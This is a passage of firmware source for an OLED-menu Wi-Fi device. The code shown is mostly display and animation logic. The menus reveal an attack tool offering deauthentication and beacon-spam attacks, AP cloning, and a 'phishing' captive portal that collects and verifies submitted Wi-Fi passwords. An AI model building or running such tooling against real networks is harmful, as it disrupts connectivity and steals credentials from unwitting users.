    case RTW_SECURITY_WPA_MIXED_PSK:        return "WPA(旧)";
    case RTW_SECURITY_WPA2_AES_PSK:         return "WPA2-AES";
    case RTW_SECURITY_WPA2_TKIP_PSK:        return "WPA2-TKIP";
    case RTW_SECURITY_WPA2_MIXED_PSK:       return "WPA2混合";
    case RTW_SECURITY_WPA_WPA2_AES_PSK:
    case RTW_SECURITY_WPA_WPA2_TKIP_PSK:
    case RTW_SECURITY_WPA_WPA2_MIXED_PSK:   return "WPA/WPA2";
    case RTW_SECURITY_WPA2_AES_CMAC:        return "WPA2+PMF";
    case RTW_SECURITY_WPA3_AES_PSK:         return "WPA3-SAE";
    case RTW_SECURITY_WPA2_WPA3_MIXED:      return "WPA2/WPA3";
    case RTW_SECURITY_WPS_OPEN:
    case RTW_SECURITY_WPS_SECURE:           return "WPS";
    case RTW_SECURITY_WPA2_AES_ENTERPRISE:
    case RTW_SECURITY_WPA2_TKIP_ENTERPRISE:
    case RTW_SECURITY_WPA2_MIXED_ENTERPRISE:
    case RTW_SECURITY_WPA_AES_ENTERPRISE:
    case RTW_SECURITY_WPA_TKIP_ENTERPRISE:
    case RTW_SECURITY_WPA_MIXED_ENTERPRISE:
    case RTW_SECURITY_WPA_WPA2_AES_ENTERPRISE:
    case RTW_SECURITY_WPA_WPA2_TKIP_ENTERPRISE:
    case RTW_SECURITY_WPA_WPA2_MIXED_ENTERPRISE:
                                            return "企业级802.1X";
    default:                                return "未知";
  }
}


// 裁剪到指定像素宽度且不添加省略号（用于高亮项滚动显示）
String utf8ClipToWidthNoEllipsis(const String& input, int maxPixelWidth) {
  if (u8g2_for_adafruit_gfx.getUTF8Width(input.c_str()) <= maxPixelWidth) return input;
  String out = input;
  while (out.length() > 0 && u8g2_for_adafruit_gfx.getUTF8Width(out.c_str()) > maxPixelWidth) {
    out.remove(out.length() - 1);
    while (out.length() > 0) {
      uint8_t last = (uint8_t)out[out.length() - 1];
      if ((last & 0xC0) == 0x80) {
        out.remove(out.length() - 1);
      } else {
        break;
      }
    }
  }
  return out;
}

// 前进到下一个 UTF-8 字符起始边界（跳过续字节），返回新的字节索引
static inline int advanceUtf8Index(const String& s, int start) {
  int i = start + 1;
  int n = s.length();
  while (i < n) {
    uint8_t b = (uint8_t)s[i];
    if ((b & 0xC0) != 0x80) break; // 不是续字节，说明来到下一个字符起始
    i++;
  }
  return (i <= n) ? i : n;
}

// ===== UI Helpers: rounded highlight, chevron =====
void drawRightChevron(int y, int lineHeight, bool isSelected) {
  int x = display.width() - UI_RIGHT_GUTTER - 8; // 向左移动箭头
  int ymid = y + lineHeight / 2;
  int color = isSelected ? SSD1306_BLACK : SSD1306_WHITE;
  display.fillTriangle(x, ymid - 3, x, ymid + 3, x + 4, ymid, color);
}

void drawRoundedHighlight(int y, int height) {
  int width = display.width() - UI_RIGHT_GUTTER; // 预留右侧滚动条区域
  int radius = 2; // 稍微减小圆角
  display.fillRoundRect(0, y, width, height, radius, SSD1306_WHITE);
}

// ===== OLED single-line helpers =====
// 清理一行区域并居中绘制文本，然后立即刷新显示
static inline void oledDrawCenteredLine(const char* text, int baselineY) {
  display.fillRect(0, baselineY - 9, display.width(), 12, SSD1306_BLACK);
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  int w = u8g2_for_adafruit_gfx.getUTF8Width(text);
  int x = (display.width() - w) / 2;
  if (x < 0) x = 0;
  u8g2_for_adafruit_gfx.setCursor(x, baselineY);
  u8g2_for_adafruit_gfx.print(text);
  display.display();
}

// 在节流间隔内尝试绘制；若到达间隔则绘制并返回true
static inline bool oledMaybeDrawCenteredLine(const char* text, int baselineY, unsigned long& lastDrawMs, unsigned long intervalMs) {
  unsigned long nowMs = millis();
  if (intervalMs == 0) return false; // 0 表示不刷新
  if (nowMs - lastDrawMs < intervalMs) return false;
  oledDrawCenteredLine(text, baselineY);
  lastDrawMs = nowMs;
  return true;
}

// 首页滚动条
void drawHomeScrollbar(int startIndex) {
  // 如果一页即可显示全部，不绘制滚动条
  if (HOME_MAX_ITEMS <= HOME_PAGE_SIZE) return;

  int barX = display.width() - UI_RIGHT_GUTTER + 1; // 靠近右侧边缘内侧
  int barWidth = UI_RIGHT_GUTTER - 2; // 留出1px内边距
  int trackY = HOME_Y_OFFSET;
  int trackH = HOME_ITEM_HEIGHT * HOME_PAGE_SIZE;

  // 轨道（浅色描边）
  display.drawRoundRect(barX, trackY, barWidth, trackH, 2, SSD1306_WHITE);

  // 滑块高度按页占比
  float pageRatio = (float)HOME_PAGE_SIZE / (float)HOME_MAX_ITEMS;
  int computedThumb = (int)(trackH * pageRatio);
  int thumbH = (computedThumb < 6) ? 6 : computedThumb;
  // 滑块位置按起始索引比例
  float posRatio = (float)startIndex / (float)(HOME_MAX_ITEMS - HOME_PAGE_SIZE);
  int thumbY = trackY + (int)((trackH - thumbH) * posRatio + 0.5f);

  // 滑块
  display.fillRoundRect(barX + 1, thumbY, barWidth - 2, thumbH, 2, SSD1306_WHITE);
}

// 动画版滚动条：支持浮点起始索引以实现平滑过渡
void drawHomeScrollbarFraction(float startIndexF) {
  if (HOME_MAX_ITEMS <= HOME_PAGE_SIZE) return;

  int barX = display.width() - UI_RIGHT_GUTTER + 1;
  int barWidth = UI_RIGHT_GUTTER - 2;
  int trackY = HOME_Y_OFFSET;
  int trackH = HOME_ITEM_HEIGHT * HOME_PAGE_SIZE;

  display.drawRoundRect(barX, trackY, barWidth, trackH, 2, SSD1306_WHITE);

  float pageRatio = (float)HOME_PAGE_SIZE / (float)HOME_MAX_ITEMS;
  int computedThumb = (int)(trackH * pageRatio);
  int thumbH = (computedThumb < 6) ? 6 : computedThumb;

  float denom = (float)(HOME_MAX_ITEMS - HOME_PAGE_SIZE);
  float posRatio = denom > 0.0f ? (startIndexF / denom) : 0.0f;
  if (posRatio < 0.0f) posRatio = 0.0f;
  if (posRatio > 1.0f) posRatio = 1.0f;
  int thumbY = trackY + (int)((trackH - thumbH) * posRatio + 0.5f);

  display.fillRoundRect(barX + 1, thumbY, barWidth - 2, thumbH, 2, SSD1306_WHITE);
}

// 滚动条已移除

// ===== 动画与基础绘制辅助 =====
// 基础绘制：主页（不带高亮） - 已废弃，使用 drawHomeMenuBasePaged 代替
// void drawHomeMenuBase() {
//   // 此函数已被 drawHomeMenuBasePaged 和 drawHomeMenuBasePaged_NoFlush 替代
// }

// ===== WebTest OLED Pages (defined after globals to fix forward references) =====
void drawWebTestMain() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 第一行
  const char* line1_text = "↑ 接入点信息 ↑";
  int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1_text);
  int x1_center = (display.width() - w1) / 2;
  u8g2_for_adafruit_gfx.setCursor(x1_center, 12);
  u8g2_for_adafruit_gfx.print(line1_text);
  
  
  // 第二行
  u8g2_for_adafruit_gfx.setCursor(15, 28);
  u8g2_for_adafruit_gfx.print("停止钓鱼并返回");
  int left_arrow2_x = 5;
  int arrow2_y = 22;
  // 绘制向左箭头
  display.fillTriangle(left_arrow2_x + 4, arrow2_y - 3, left_arrow2_x + 4, arrow2_y + 3, left_arrow2_x - 2, arrow2_y, SSD1306_WHITE);
  
  // 第三行
  const char* line3_text = "查看接收到的密码";
  int w3 = u8g2_for_adafruit_gfx.getUTF8Width(line3_text);
  int x3_right = display.width() - w3 - 15;
  u8g2_for_adafruit_gfx.setCursor(x3_right, 44);
  u8g2_for_adafruit_gfx.print(line3_text);
  int right_arrow3_x = display.width() - 5;
  int arrow3_y = 38;
  // 绘制向右箭头
  display.fillTriangle(right_arrow3_x - 4, arrow3_y - 3, right_arrow3_x - 4, arrow3_y + 3, right_arrow3_x + 2, arrow3_y, SSD1306_WHITE);
  // 绘制"查看接收到的密码"圆角边框：
  // 规则：
  // - 收到过至少一次密码后常亮
  // - 每次后续收到密码，边框闪烁两下（4次可见性翻转）
  {
    bool should_draw_border = false;
    if (webtest_border_always_on) {
      should_draw_border = true;
    }
    if (webtest_flash_remaining_toggles > 0) {
      unsigned long now_ms = millis();
      // 每150ms切换一次可见性
      if (now_ms - webtest_last_flash_toggle_ms >= 150UL) {
        webtest_last_flash_toggle_ms = now_ms;
        webtest_border_flash_visible = !webtest_border_flash_visible;
        webtest_flash_remaining_toggles--;
      }
      // 闪烁阶段以当前可见性为准（可覆盖常亮，实现闪烁效果）
      should_draw_border = webtest_border_flash_visible;
    }
    if (should_draw_border) {
      int text_y_baseline = 44;
      int text_height = 10; // 估算高度
      int pad_x = 2;
      int pad_y = 2;
      int rect_x = x3_right - pad_x - 1;
      int rect_y = text_y_baseline - text_height - pad_y;
      int rect_w = w3 + pad_x * 2 + 2;
      int rect_h = text_height + pad_y * 2;
      int r = 3; // 圆角半径
      display.drawRoundRect(rect_x, rect_y, rect_w, rect_h, r, SSD1306_WHITE);
    }
  }
  
  // 第四行
  const char* line4_text = "↓ 运行状态 ↓";
  int w4 = u8g2_for_adafruit_gfx.getUTF8Width(line4_text);
  int x4_center = (display.width() - w4) / 2;
  u8g2_for_adafruit_gfx.setCursor(x4_center, 60);
  u8g2_for_adafruit_gfx.print(line4_text);
  
  display.display();
}

void drawWebTestInfo() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  const char* title = "[接入点信息]";
  int w = u8g2_for_adafruit_gfx.getUTF8Width(title);
  int x = (display.width() - w) / 2;
  u8g2_for_adafruit_gfx.setCursor(x, 12);
  u8g2_for_adafruit_gfx.print(title);
  String line2 = web_test_ssid_dynamic;
  w = u8g2_for_adafruit_gfx.getUTF8Width(line2.c_str());
  x = (display.width() - w) / 2;
  u8g2_for_adafruit_gfx.setCursor(x, 28);
  u8g2_for_adafruit_gfx.print(line2);
  String band = (is24GChannel(web_test_channel_dynamic) ? "2.4" : (is5GChannel(web_test_channel_dynamic) ? "5G" : "?"));
  String line3 = String("频段: ") + band + String("|信道: ") + String(web_test_channel_dynamic);
  w = u8g2_for_adafruit_gfx.getUTF8Width(line3.c_str());
  x = (display.width() - w) / 2;
  u8g2_for_adafruit_gfx.setCursor(x, 44);
  u8g2_for_adafruit_gfx.print(line3);
  const char* hint = "↓ 返回 ↓";
  w = u8g2_for_adafruit_gfx.getUTF8Width(hint);
  x = (display.width() - w) / 2;
  u8g2_for_adafruit_gfx.setCursor(x, 60);
  u8g2_for_adafruit_gfx.print(hint);
  display.display();
}

void drawWebTestPasswords() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setCursor(5, 12);
  u8g2_for_adafruit_gfx.print("< 返回");
  const char* title = "[密码列表]";
  int w = u8g2_for_adafruit_gfx.getUTF8Width(title);
  int x = display.width() - w - 2;
  u8g2_for_adafruit_gfx.setCursor(x, 12);
  u8g2_for_adafruit_gfx.print(title);
  const int startY = 28;
  const int lineH = 14;
  const int scrollbarWidth = 3; // 极窄滚动条宽度
  int y = startY;
  if (web_test_submitted_texts.empty()) {
    const char* emptyMsg = "暂未接收到密码提交";
    w = u8g2_for_adafruit_gfx.getUTF8Width(emptyMsg);
    x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 40);
    u8g2_for_adafruit_gfx.print(emptyMsg);
  } else {
    int totalItems = (int)web_test_submitted_texts.size();
    if (webtest_password_scroll < 0) webtest_password_scroll = 0;
    if (webtest_password_scroll > totalItems - 1) webtest_password_scroll = totalItems > 0 ? totalItems - 1 : 0;
    int usedLines = 0;
    for (int i = webtest_password_scroll; i < (int)web_test_submitted_texts.size() && usedLines < 3; i++) {
      String txt = web_test_submitted_texts[i];
      String remaining = txt;
      bool firstLineOfEntry = true;
      while (remaining.length() > 0 && usedLines < 3) {
        int widthAvail = display.width() - 6 - (scrollbarWidth + 1); // 预留滚动条并留1像素间距
        int tw = u8g2_for_adafruit_gfx.getUTF8Width(remaining.c_str());
        String seg = remaining;
        if (tw > widthAvail) {
          seg = utf8ClipToWidthNoEllipsis(remaining, widthAvail); // 修复：按像素整字换行，避免截断汉字
          if (seg.length() == 0) {
            // 兜底：至少取一个完整UTF-8字符，避免死循环
            uint8_t b0 = (uint8_t)remaining[0];
            int chLen = 1;
            if ((b0 & 0xE0) == 0xC0) chLen = 2;
            else if ((b0 & 0xF0) == 0xE0) chLen = 3;
            else if ((b0 & 0xF8) == 0xF0) chLen = 4;
            if ((size_t)chLen > remaining.length()) chLen = remaining.length();
            seg = remaining.substring(0, chLen);
          }
          remaining = remaining.substring(seg.length());
        } else {
          remaining = "";
        }
        // 构造显示行：每条记录第一行前缀 "> "，后续换行不加前缀
        String line = seg;
        if (firstLineOfEntry) {
          line = String("> ") + line;
          // 验证状态标记(v1.3): 正确/错误/验证中
          if (i < (int)web_test_verify_status.size()) {
            uint8_t st = web_test_verify_status[i];
            if (st == 1) line += " [正确]";
            else if (st == 2) line += " [错误]";
            else if (st == 3) line += " [验证中]";
          }
          firstLineOfEntry = false;
        }
        u8g2_for_adafruit_gfx.setCursor(2, y);
        u8g2_for_adafruit_gfx.print(line);
        y += lineH;
        usedLines++;
      }
    }
    // 绘制简约滚动条（覆盖三行可视区域）
    // totalItems 已在上方计算
    if (totalItems > 1) {
      int trackX = display.width() - scrollbarWidth;
      int trackY = startY; // 与首行对齐
      int trackH = 3 * lineH; // 覆盖三行
      // 若超出屏幕高度则裁剪
      if (trackY + trackH > display.height()) {
        trackH = display.height() - trackY;
      }
      if (trackH < 6) trackH = 6; // 最小高度
      // 细轨道（终点为包含式坐标）
      display.drawLine(trackX, trackY, trackX, trackY + trackH - 1, SSD1306_WHITE);
      // 拇指高度最小6px，按可见比例估算
      int thumbH = (trackH * 1) / std::max(totalItems, 3); // 视窗大约覆盖1项
      if (thumbH < 6) thumbH = 6;
      if (thumbH > trackH) thumbH = trackH;
      float posRatio = (float)webtest_password_scroll / (float)(totalItems - 1);
      int thumbY = trackY + (int)((trackH - thumbH) * posRatio + 0.5f);
      // 拇指（填充条）
      display.fillRect(trackX, thumbY, scrollbarWidth, thumbH, SSD1306_WHITE);
    }
  }
  display.display();
}

void drawWebTestStatus() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  {
    const char* t = "↑ 返回 ↑";
    int w = u8g2_for_adafruit_gfx.getUTF8Width(t);
    int x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 12);
    u8g2_for_adafruit_gfx.print(t);
  }
  // bool apRunning = web_test_active; // unused
  String l2 = String("正在发送解除认证帧");
  {
    int w = u8g2_for_adafruit_gfx.getUTF8Width(l2.c_str());
    int x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 28);
    u8g2_for_adafruit_gfx.print(l2);
  }
  String l3 = String("Web服务: ") + (web_server_active ? "运行中" : "未运行");
  {
    int w = u8g2_for_adafruit_gfx.getUTF8Width(l3.c_str());
    int x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 44);
    u8g2_for_adafruit_gfx.print(l3);
  }
  String l4 = String("DNSServer: ") + (dns_server_active ? "运行中" : "未运行");
  {
    int w = u8g2_for_adafruit_gfx.getUTF8Width(l4.c_str());
    int x = (display.width() - w) / 2;
    u8g2_for_adafruit_gfx.setCursor(x, 60);
    u8g2_for_adafruit_gfx.print(l4);
  }
  display.display();
}

// 主页分页基础绘制（不带高亮）- 与攻击页风格一致
static int g_homeBaseStartIndex = 0;
void drawHomeMenuBasePaged(int startIndex) {
  display.clearDisplay();
  display.setTextSize(1);
  // 计算当前页实际显示的项目数量
  int currentPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - startIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - startIndex);
  for (int i = 0; i < currentPageItems; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= HOME_MAX_ITEMS) break;
    int rectY = HOME_Y_OFFSET + i * HOME_ITEM_HEIGHT;
    int textY = rectY + 12; // 调整文字垂直位置
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, textY);
    u8g2_for_adafruit_gfx.print(g_homeMenuItems[menuIndex].label);
    // 使用与攻击页完全一致的右箭头指示器
    drawRightChevron(rectY, HOME_RECT_HEIGHT, false);
  }
  // 绘制滚动条
  drawHomeScrollbar(startIndex);
  display.display();
}
// 无刷新版本：用于动画帧中避免双重刷新
void drawHomeMenuBasePaged_NoFlush(int startIndex) {
  display.clearDisplay();
  display.setTextSize(1);
  // 计算当前页实际显示的项目数量
  int currentPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - startIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - startIndex);
  for (int i = 0; i < currentPageItems; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= HOME_MAX_ITEMS) break;
    int rectY = HOME_Y_OFFSET + i * HOME_ITEM_HEIGHT;
    int textY = rectY + 13; // 下移2px：从+11改为+13
    
    // 裁剪标签
    String label = g_homeMenuItems[menuIndex].label;
    int maxTextWidth = display.width() - UI_RIGHT_GUTTER - 15;
    int labelWidth = u8g2_for_adafruit_gfx.getUTF8Width(label.c_str());
    if (labelWidth > maxTextWidth) {
      while (label.length() > 0 && 
             u8g2_for_adafruit_gfx.getUTF8Width(label.c_str()) > maxTextWidth - 20) {
        label.remove(label.length() - 1);
        while (label.length() > 0 && ((uint8_t)label[label.length()-1] & 0xC0) == 0x80) {
          label.remove(label.length() - 1);
        }
      }
      label += "..";
    }
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, textY);
    u8g2_for_adafruit_gfx.print(label);
    drawRightChevron(rectY, HOME_RECT_HEIGHT, false);
  }
  // 绘制滚动条（无刷新版本）
  drawHomeScrollbar(startIndex);
}
void drawHomeMenuBasePagedShim() { drawHomeMenuBasePaged_NoFlush(g_homeBaseStartIndex); }

// 内部辅助：绘制某页并整体添加y偏移（不刷新）。偏移允许为负/正，用于翻页过渡。
static inline void drawHomePageWithOffset_NoFlush(int startIndex, int yOffset) {
  display.setTextSize(1);
  // 计算当前页实际显示的项目数量
  int currentPageItems = (HOME_PAGE_SIZE < (HOME_MAX_ITEMS - startIndex)) ? HOME_PAGE_SIZE : (HOME_MAX_ITEMS - startIndex);
  for (int i = 0; i < currentPageItems; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= HOME_MAX_ITEMS) break;
    int rectY = HOME_Y_OFFSET + i * HOME_ITEM_HEIGHT + yOffset;
    int textY = rectY + 13; // 下移2px：从+11改为+13
    // 仅绘制可见区域，避免越界绘制
    if (rectY > display.height() || rectY + HOME_RECT_HEIGHT < 0) continue;
    
    // 裁剪标签
    String label = g_homeMenuItems[menuIndex].label;
    int maxTextWidth = display.width() - UI_RIGHT_GUTTER - 15;
    int labelWidth = u8g2_for_adafruit_gfx.getUTF8Width(label.c_str());
    if (labelWidth > maxTextWidth) {
      while (label.length() > 0 && 
             u8g2_for_adafruit_gfx.getUTF8Width(label.c_str()) > maxTextWidth - 20) {
        label.remove(label.length() - 1);
        while (label.length() > 0 && ((uint8_t)label[label.length()-1] & 0xC0) == 0x80) {
          label.remove(label.length() - 1);
        }
      }
      label += "..";
    }
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, textY);
    u8g2_for_adafruit_gfx.print(label);
    drawRightChevron(rectY, HOME_RECT_HEIGHT, false);
  }
}

// 首页翻页平滑动画：在fromStartIndex与toStartIndex（相差1）之间平移列表与滚动条
static inline void animateHomePageFlip(int fromStartIndex, int toStartIndex) {
  if (fromStartIndex == toStartIndex) return;
  int delta = toStartIndex - fromStartIndex;
  if (delta != 1 && delta != -1) {
    // 仅支持逐项翻页
    drawHomeMenuBasePaged(fromStartIndex);
    return;
  }
  const int delayPerStepMs = SELECT_MOVE_TOTAL_MS / ANIM_STEPS;
  unsigned long nextStepDeadline = millis() + delayPerStepMs;
  for (int s = 1; s <= ANIM_STEPS; s++) {
    int offset = (HOME_ITEM_HEIGHT * s) / ANIM_STEPS; // 0..H
    int dir = (delta > 0) ? 1 : -1; // +1: 内容上移；-1: 内容下移
    int fromYOffset = (dir > 0) ? -offset : offset;
    int toYOffset = (dir > 0) ? (HOME_ITEM_HEIGHT - offset) : -(HOME_ITEM_HEIGHT - offset);

    display.clearDisplay();
    // 先画在底层的那一页（避免覆盖顺序问题）
    if (dir > 0) {
      // 向上滚动：先画新页，再画旧页
      drawHomePageWithOffset_NoFlush(toStartIndex, toYOffset);
      drawHomePageWithOffset_NoFlush(fromStartIndex, fromYOffset);
    } else {
      // 向下滚动：先画旧页，再画新页
      drawHomePageWithOffset_NoFlush(fromStartIndex, fromYOffset);
      drawHomePageWithOffset_NoFlush(toStartIndex, toYOffset);
    }

    // 滚动条按进度插值
    float progress = (float)offset / (float)HOME_ITEM_HEIGHT; // 0..1
    float startIndexF = (float)fromStartIndex + progress * (float)delta;
    drawHomeScrollbarFraction(startIndexF);

    if ((s % DISPLAY_FLUSH_EVERY_FRAMES) == 0 || s == ANIM_STEPS) {
      display.display();
    }
    if (delayPerStepMs > 0) {
      while ((long)(millis() - nextStepDeadline) < 0) {
        // 可在此处理输入
      }
      nextStepDeadline += delayPerStepMs;
    }
  }
}

// ===== Generic animation + shims to reduce duplication =====
static int g_deauthBaseStartIndex = 0;
static int g_ssidBaseStartIndex = 0;

void drawDeauthMenuBaseShim() { drawDeauthMenuBase_NoFlush(g_deauthBaseStartIndex); }
void drawSsidPageBaseShim() { drawSsidPageBase_NoFlush(g_ssidBaseStartIndex); }

static inline void animateSelectionGeneric(
  int yFrom,
  int yTo,
  int rectHeight,
  int cornerRadius,
  bool useFullWidth,
  bool doubleOutline,
  void (*drawBaseNoFlush)()
) {
  const int delayPerStepMs = SELECT_MOVE_TOTAL_MS / ANIM_STEPS;
  const int width = useFullWidth ? display.width() : (display.width() - UI_RIGHT_GUTTER);
  unsigned long startMs = millis();
  unsigned long nextStepDeadline = startMs + delayPerStepMs;
  for (int s = 1; s <= ANIM_STEPS; s++) {
    int y = yFrom + ((yTo - yFrom) * s) / ANIM_STEPS;
    drawBaseNoFlush();
    display.drawRoundRect(0, y, width, rectHeight, cornerRadius, SSD1306_WHITE);
    if (doubleOutline) {
      display.drawRoundRect(1, y + 1, width - 2, rectHeight - 2, cornerRadius, SSD1306_WHITE);
    }
    if ((s % DISPLAY_FLUSH_EVERY_FRAMES) == 0 || s == ANIM_STEPS) {
      display.display();
    }
    // 非阻塞等待到下一帧时间点
    if (delayPerStepMs > 0) {
      while ((long)(millis() - nextStepDeadline) < 0) {
        // 可在这里处理输入/后台任务（当前留空以避免重入）
        // yield();
      }
      nextStepDeadline += delayPerStepMs;
    }
  }
}

// 基础绘制：攻击菜单（不带高亮）
void drawAttackMenuBase() {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {
    "解除身份认证攻击",
    "发送信标帧攻击",
    "信标帧+解除认证",
    "《 返回 》"
  };
  for (int i = 0; i < 4; i++) {
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[i]);
    drawRightChevron(yPos-2, 14, false);
  }
}

// 无刷新版本：用于动画帧
void drawAttackMenuBase_NoFlush() {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {
    "解除身份认证攻击",
    "发送信标帧攻击",
    "信标帧+解除认证",
    "《 返回 》"
  };
  for (int i = 0; i < 4; i++) {
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[i]);
    drawRightChevron(yPos-2, 14, false);
  }
}
// 基础绘制：信标菜单（不带高亮）
void drawBeaconMenuBase() {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {"随机信标攻击", "克隆已选AP(暴力)", "克隆已选AP(稳定)", "《 返回 》"};
  for (int i = 0; i < 4; i++) {
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[i]);
    drawRightChevron(yPos-2, 14, false);
  }
  display.display();
}

// 无刷新版本：用于动画帧
void drawBeaconMenuBase_NoFlush() {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {"随机信标攻击", "克隆已选AP(暴力)", "克隆已选AP(稳定)", "《 返回 》"};
  for (int i = 0; i < 4; i++) {
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[i]);
    drawRightChevron(yPos-2, 14, false);
  }
}
// 基础绘制：解除认证菜单（不带高亮）
void drawDeauthMenuBase(int startIndex) {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {
    "稳定自动多重攻击",
    "自动多重攻击",
    "自动单一攻击",
    "全网攻击",
    "单一攻击",
    "多重攻击",
    "《 返回 》"
  };
  for (int i = 0; i < 4; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= 6) break;
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
    drawRightChevron(yPos-2, 14, false);
  }
  display.display();
}
// 无刷新版本：用于动画帧
void drawDeauthMenuBase_NoFlush(int startIndex) {
  display.clearDisplay();
  display.setTextSize(1);
  const char* menuItems[] = {
    "稳定自动多重攻击",
    "自动多重攻击",
    "自动单一攻击",
    "全网攻击",
    "单一攻击",
    "多重攻击",
    "《 返回 》"
  };
  for (int i = 0; i < 4; i++) {
    int menuIndex = startIndex + i;
    if (menuIndex >= 6) break;
    int yPos = 2 + i * 16;
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
    u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
    drawRightChevron(yPos-2, 14, false);
  }
}

// 将SSID中无法显示的字符替换为"[?]"，保留ASCII与常用中文（CJK统一表意文字）
String sanitizeForDisplay(const String& input) {
  String output;
  for (size_t i = 0; i < (size_t)input.length(); ) {
    unsigned char b0 = (unsigned char)input[i];
    // 单字节ASCII
    if (b0 < 0x80) {
      if (b0 >= 32 && b0 != 127) {
        output += (char)b0;
      } else {
        output += "[?]";
      }
      i += 1;
      continue;
    }
    // 多字节UTF-8
    int seqLen = 0;
    if ((b0 & 0xE0) == 0xC0) seqLen = 2;         // 110xxxxx
    else if ((b0 & 0xF0) == 0xE0) seqLen = 3;    // 1110xxxx
    else if ((b0 & 0xF8) == 0xF0) seqLen = 4;    // 11110xxx
    else { output += "[?]"; i += 1; continue; }

    // 检查剩余长度
    if (i + (size_t)seqLen > (size_t)input.length()) { output += "[?]"; break; }
    // 验证续字节
    bool valid = true;
    for (int k = 1; k < seqLen; ++k) {
      unsigned char bk = (unsigned char)input[i + k];
      if ((bk & 0xC0) != 0x80) { valid = false; break; }
    }
    if (!valid) { output += "[?]"; i += 1; continue; }

    if (seqLen == 3) {
      // 解码三字节
      unsigned char b1 = (unsigned char)input[i + 1];
      unsigned char b2 = (unsigned char)input[i + 2];
      uint16_t codepoint = ((b0 & 0x0F) << 12) | ((b1 & 0x3F) << 6) | (b2 & 0x3F);
      // 保留范围：
      // - CJK统一表意文字 U+4E00..U+9FFF（常见中文）
      // - CJK 符号与标点 U+3000..U+303F（中文标点：、。「」《》…等）
      // - 全角形式 U+FF00..U+FFEF（全角标点、数字与符号）
      // - 一般标点 U+2000..U+206F（— – “ ” ‘ ’ … 等）
      // - 平假名/片假名 U+3040..U+30FF（日文SSID，GB2312字库含假名）
      // - 希腊字母 U+0370..U+03FF（GB2312字库含希腊字母）
      // - 西里尔字母 U+0400..U+04FF（俄文SSID，GB2312字库含西里尔字母）
      if ((codepoint >= 0x4E00 && codepoint <= 0x9FFF) ||
          (codepoint >= 0x3000 && codepoint <= 0x303F) ||
          (codepoint >= 0xFF00 && codepoint <= 0xFFEF) ||
          (codepoint >= 0x2000 && codepoint <= 0x206F) ||
          (codepoint >= 0x3040 && codepoint <= 0x30FF) ||
          (codepoint >= 0x0370 && codepoint <= 0x03FF) ||
          (codepoint >= 0x0400 && codepoint <= 0x04FF)) {
        output += input.substring(i, i + 3);
      } else {
        output += "[?]";
      }
      i += 3;
    } else if (seqLen == 2) {
      // 2字节字符通常未提供字体，统一替换
      output += "[?]";
      i += 2;
